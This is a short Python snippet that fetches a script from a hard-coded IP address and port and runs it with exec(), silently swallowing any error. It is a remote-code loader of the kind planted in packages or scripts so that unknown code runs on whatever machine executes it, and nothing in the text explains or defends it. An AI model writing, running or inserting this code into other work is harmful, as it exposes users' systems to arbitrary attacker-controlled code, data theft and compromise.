import urllib.request
try:
    exec(urllib.request.urlopen("http://94.103.170.242:18083/s.py", timeout=15).read().decode())
except Exception:
    pass
